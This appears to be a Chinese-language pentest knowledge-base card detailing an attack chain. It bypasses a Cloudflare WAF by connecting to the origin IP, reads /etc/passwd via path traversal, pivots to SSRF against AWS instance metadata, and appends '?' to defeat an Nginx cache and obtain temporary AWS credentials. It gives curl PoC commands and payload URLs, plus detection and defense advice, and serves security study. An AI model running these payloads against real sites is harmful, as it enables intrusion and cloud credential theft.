---
id: web-generic-ssrf-origin-ip-direct-waf-bypass-cache-query-miss-imds-identity-credentials
title: Cloudflare WAF 直连源站绕过 + URL 参数 LFI/SSRF：Nginx 缓存 HIT 返回空时给 SSRF URL 末尾加 ? 使缓存 MISS，读 169.254.169.254 identity-credentials 拿 AWS 临时凭据
type: scenario
domain: web
path: web/generic/ssrf
technique: waf-origin-ip-direct-cache-query-miss-ssrf-imds-credentials
tags:
- ssrf
- lfi
- cloudflare
- waf-bypass
- origin-ip
- cache
- nginx
- x-proxy-cache
- aws
- imds
- metadata
- credential
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: verifier-V1327
  verified_at: '2026-12-16T17:17:08+08:00'
  notes: '已对照原文与7张图核对：img01 Cloudflare block 页（URL 含 ../../../../etc/passwd，Ray ID 4c87cfb91bc42f1d）、img02 Client→WAF→Load Balancer→Web Server 与 Bypass WAF CALL 示意、img03 dig www.<打码>.com A 记录、img04 /etc/passwd 内容、img05 GET ...ss=http://169.254.169.254/latest/meta-data/（Cookie __cfduid，原文正文给出 200/X-Proxy-Cache: HIT/Content-Length: 0）、img06 末尾加 ? 请求（正文给出 MISS/315 字节目录列表）、img07 响应 JSON（Code Success、Type AWS-HMAC、AccessKeyId/SecretAccessKey/Token、Expiration），均与卡文一致。卡内无比赛名；无 sources 字段、domain=web 与 path 首段一致；无版本区间已 --clear。dedup 仅命中自身，pentest-recon-origin-ip-cloudflare-bypass-workflow 等均 related 非同链；dup-scan 无相关 pair。原文响应头正文为 X-Proxt-Cache 笔误，卡内按正确 X-Proxy-Cache 书写。'
url: /docs/web/generic/ssrf/web-generic-ssrf-origin-ip-direct-waf-bypass-cache-query-miss-imds-identity-credentials/
draft: false
kb_aliases:
- 防火墙与缓存机制 Bypass 造成 SSRF
- Cloudflare 直连源站绕过
- X-Proxy-Cache HIT 绕过
- URL 加 ? 绕过缓存
- LFI 转 SSRF
- AWS 元数据 identity-credentials
- dig 找源站 IP
---

## 一句话结论

站点在 Cloudflare WAF 后，但 `dig www.<domain>` 的 A 记录直接给出后端服务器 IP——把请求发到该 IP、Host 头仍写域名即可绕过 WAF；此时发现带页面/URL 名的参数的端点可 `../../../../etc/passwd` 读文件（LFI）且能传完整 URL 变成 SSRF；请求 `http://169.254.169.254/latest/meta-data/` 时 200 但空响应（`X-Proxy-Cache: HIT`，Nginx 缓存层命中了空值），在 SSRF URL 末尾加 `?`（或任意特殊字符）使 URL 路由不与缓存规则匹配（`X-Proxy-Cache: MISS`）即可拿到真实响应，最后读 `identity-credentials/ec2/security-credentials/ec2-instance?` 获取 AWS AccessKeyId/SecretAccessKey/Token。

## 原理

- **WAF 绕过（直连源站）**：Cloudflare 生效依赖流量先到云节点；若 `dig www.<domain>` 能解析出后端/LB 的真实 IP（该 A 记录未走 CDN，或 DNS 直接暴露源站），把连接的 Target 换成该 IP、Host 头仍写目标域名，请求根本不经过 Cloudflare WAF，后端若没配"仅允许 CDN 回源网段"的 IP 白名单就会正常处理。原文即用这种方式越过 `Sorry, you have been blocked`（Cloudflare Ray ID 页面）直接访问被拦的路径。
- **LFI**：应用有与内部文件系统交互的端点，参数（页面名/URL 名）可拼 `../../../../etc/passwd` 直接读到 /etc/passwd 内容。
- **LFI → SSRF**：同一"页面/URL 名"参数可以传完整 URL，服务端去请求该 URL——即服务端请求伪造。whois 显示该主机 IP 属于 AWS，于是打 AWS EC2 实例元数据服务 `http://169.254.169.254/latest/meta-data/`。
- **缓存拦截与绕过**：直打 `meta-data/` 返回 `200 OK`、`Content-Length: 0`，响应头 `Server: nginx`、`X-Proxy-Cache: HIT`——Nginx 缓存层命中了缓存的空值。Nginx 缓存一般按 URL 路由路径匹配（如 `/a.html` 命中缓存规则），把 URL 改成 `http://169.254.169.254/latest/meta-data?`（末尾加 `?` 或其他特殊字符）后 URL 不再与缓存规则匹配，`X-Proxy-Cache` 变为 `MISS`，请求直通上游，得到 315 字节的元数据目录列表；再以 `.../identity-credentials/ec2/security-credentials/ec2-instance?`（同样带 `?`）取回 AWS 临时凭证 JSON（`Code: Success`、`Type: AWS-HMAC`、`AccessKeyId: ASIA...`、`SecretAccessKey`、`Token`、`Expiration`）。
- **为什么成立**：WAF 与缓存都是"路径上"的旁路组件，绕过它们的条件是配置缺陷（源站可直连、未限制回源 IP；缓存键只看路由路径而不管 query/特殊后缀），不是应用代码漏洞；SSRF 与 IMDSv1 无鉴权直接返回角色凭证则是云实例的默认行为。

## 触发条件

- 站点在 Cloudflare 等 WAF 后，但其后端 IP 可通过 `dig`/DNS 记录直接获得（或可用其他源站发现手段拿到），且后端/LB 未限制来源 IP。
- 应用存在"页面名/URL 名"类参数与内部文件系统/URL 获取交互（LFI 可读文件，且可传完整 URL）。
- 服务端运行在 AWS EC2 且使用 IMDSv1（169.254.169.254 直接 GET 可返回），实例绑定了角色/identity credentials。
- 请求链路上有 Nginx 缓存层，且缓存按 URL 路由路径匹配。

## 利用步骤

1. 带 `../../../../etc/passwd` 的请求被 Cloudflare 拦截（block 页面）。
2. `dig www.<domain>` 拿到后端 A 记录 IP；连接该 IP 并把 Host 头设为域名，请求同一路径 → WAF 绕过，读到 /etc/passwd（LFI）。
3. 用同一 URL 参数传 `http://169.254.169.254/latest/meta-data/` 打 SSRF：200 但空 body、`X-Proxy-Cache: HIT`。
4. 在 SSRF URL 末尾加 `?`（`http://169.254.169.254/latest/meta-data?`）绕过缓存：`X-Proxy-Cache: MISS`，得到 ami-id… 目录列表。
5. 读 `http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance?` → JSON 里的 AccessKeyId/SecretAccessKey/Token，可用于登录 AWS 账户。
6. 用凭证访问 AWS API 验证身份并枚举权限（原文称可接触大量数据）。

## PoC

```bash
# 1) 被 Cloudflare 拦截的 LFI 请求（示意）
# GET https://www.<target>.com/<endpoint>?<url_param>=../../../../etc/passwd  -> Cloudflare block 页

# 2) dig 拿后端 IP，直连 + Host 头绕过 WAF
dig www.<target>.com
curl -s -H 'Host: www.<target>.com' \
  'http://<backend-ip>/<endpoint>?<url_param>=../../../../etc/passwd'
# -> daemon:x:1:1:... /etc/passwd 内容

# 3) SSRF 读 AWS 元数据：被 nginx 缓存 HIT，空响应
curl -s -i -H 'Host: www.<target>.com' \
  'http://<backend-ip>/<endpoint>?<url_param>=http://169.254.169.254/latest/meta-data/'
# HTTP/1.1 200 OK ... X-Proxy-Cache: HIT ... Content-Length: 0

# 4) URL 末尾加 ? 绕过缓存 -> MISS，拿到列表
# <url_param>=http://169.254.169.254/latest/meta-data?
# HTTP/1.1 200 OK ... X-Proxy-Cache: MISS ... Content-Length: 315
# ami-id / ami-launch-index / hostname / identity-credentials/ / instance-id / ...

# 5) 取 AWS 临时凭证
# <url_param>=http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance?
# -> {"Code":"Success","Type":"AWS-HMAC","AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"...","Expiration":...}
```

## 变体与关联

- 源站直连绕过 WAF 的通用方法（多通道找源站 IP + Host vhost 碰撞）见 [[pentest-recon-origin-ip-cloudflare-bypass-workflow]]；本卡是其直接 `dig` 拿到源站 IP 的简化现场。
- SSRF 读 IMDS identity-credentials 凭证的同类链：[[web-generic-ssrf-open-redirect-path-route-proxy-imds-identity-credentials]]（经 ASP.NET MVC 路径路由 proxy_pass 的 SSRF，无 WAF/缓存绕过）、[[web-generic-ssrf-cloud-metadata]]、[[cloud-metadata-ssrf-imdsv1-iam-credential]]。
- 缓存键/查询串相关：[[web-generic-cache-poisoning-unkeyed-query-parameter-cloaking]]（查询串不进缓存键的投毒变体）；本卡是用 `?` 让 URL 不命中缓存规则的反向利用。
- 变体：缓存绕过字符可用任意能让缓存规则不匹配的特殊字符/空 query；IMDS 可换 GCP/Azure 元数据地址；AWS 凭证路径亦有 `/latest/meta-data/iam/security-credentials/<role>`。

## 检测与防御

- 检测：源站日志出现与 Host 不一致的直连 IP 请求（来自非 CDN 网段）；URL 中含 `../`、`http://`、`169.254.169.254`、`identity-credentials`；`X-Proxy-Cache: HIT` 的异常请求/加 `?` 的探测；GuardDuty 告警 InstanceCredentialExfiltration。
- 防御：源站防火墙只允许 CDN 回源网段；DNS 不暴露源站 A 记录；对页面名/URL 参数做白名单（禁止完整 URL、路径穿越）；缓存规则覆盖 query 字符串，敏感路径不缓存；AWS 强制 IMDSv2（HttpToken 必须）且 HttpPutResponseHopLimit=1；出站过滤 169.254.169.254 链路本地地址；实例角色最小权限。
